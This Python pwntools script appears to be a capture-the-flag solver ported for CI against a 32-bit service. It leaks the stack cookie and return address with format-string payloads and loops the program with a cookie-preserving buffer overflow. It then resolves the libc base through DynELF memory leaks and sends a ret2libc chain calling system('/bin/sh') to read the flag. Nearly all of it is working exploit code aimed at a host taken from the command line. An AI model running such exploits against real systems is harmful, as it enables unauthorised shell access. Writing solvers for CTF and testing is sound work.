#!/usr/bin/env python3
# Python 3 port of solve.py for CI. The binary is a 32-bit PIE; each format
# string leaks the saved cookie + return address, then returns back into
# welcome() (a "lap"). DynELF walks memory through that leak to find the libc
# base, then a ret2libc calls system("/bin/sh"). Unlike the original solve.py,
# the gadgets/offsets aren't hardcoded: system and "/bin/sh" are resolved from
# the handout libc, so it tracks the deployed libc. Target host/port from argv;
# prints the flag instead of an interactive shell.
import struct
import sys

import pwnlib.memleak
from pwn import ELF, DynELF, context, log, p32, remote

context.log_level = "info"

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 31337
LIBC = sys.argv[3] if len(sys.argv) > 3 else "/handout/src/libc.so.6"


def dump_addr(r, address):
    r.recvuntil(b"Welcome! What is your name? ")
    r.sendline(struct.pack("<I", address) + b"%7$s" + b"STOP")
    try:
        r.recvuntil(b"Hello ")
        return r.recvuntil(b"STOP")[4:-4] + b"\x00"
    except EOFError:
        return None


def get_base_payload(cookie):
    return b"A" * 1024 + struct.pack("<I", cookie) + b"B" * 12


def get_loop_payload(cookie, ret):
    return get_base_payload(cookie) + struct.pack("<I", ret)


def first_lap(r):
    r.recvuntil(b"Welcome! What is your name? ")
    r.sendline(b"AAAA-%283$08x-%279$08x-BBBB")
    r.recvuntil(b"Hello ")
    data_a, ret1, cookie, data_b = r.recvline().strip().split(b"-")
    assert data_a == b"AAAA" and data_b == b"BBBB"
    ret1 = int(ret1, 16)
    cookie = int(cookie, 16)
    new_ret = ret1 - 5  # back into the call to welcome()
    log.info("Ret1: %08x, Cookie: %08x, loop_ret: %08x", ret1, cookie, new_ret)
    r.recvuntil(b"What can we help you with today? ")
    r.sendline(get_loop_payload(cookie, new_ret))
    return cookie, new_ret


def leak_lap(r, addr, cookie, ret):
    leak_data = dump_addr(r, addr)
    r.recvuntil(b"What can we help you with today?")
    r.sendline(get_loop_payload(cookie, ret))
    return leak_data


def rop_lap(r, cookie, ropchain):
    r.recvuntil(b"Welcome! What is your name? ")
    r.sendline(b"ZetaTwo")
    r.recvline()
    r.recvuntil(b"What can we help you with today?")
    r.sendline(get_base_payload(cookie) + ropchain)


def build_rop(libc_base):
    libc = ELF(LIBC, checksec=False)
    libc.address = libc_base
    system = libc.symbols["system"]
    binsh = next(libc.search(b"/bin/sh\x00"))
    log.info("system: %08x, /bin/sh: %08x", system, binsh)
    # ret2libc: return into system with a fake return address and &"/bin/sh".
    return p32(system) + p32(0xdeadbeef) + p32(binsh)


r = remote(HOST, PORT)
cookie, loop_ret = first_lap(r)


@pwnlib.memleak.MemLeak.NoNewlines
def leaker(addr):
    if addr == loop_ret & 0xFFFFF000:
        return b"\x7fELF"
    if addr & 0xFFF == 0:
        return b"\x7fELF"
    log.info("Addr: %08x", addr)
    return leak_lap(r, addr, cookie, loop_ret)


d = DynELF(leaker, loop_ret)
bases = d.bases()
log.info("bases: %s", {k: hex(v) for k, v in bases.items()})
libc_base = next(v for k, v in bases.items() if b"libc" in (k if isinstance(k, bytes) else k.encode()))
log.info("Libc base: %08x", libc_base)

rop_lap(r, cookie, build_rop(libc_base))

r.sendline(b"cat flag; echo DONE")
print(r.recvuntil(b"DONE", timeout=20).decode("latin-1"))
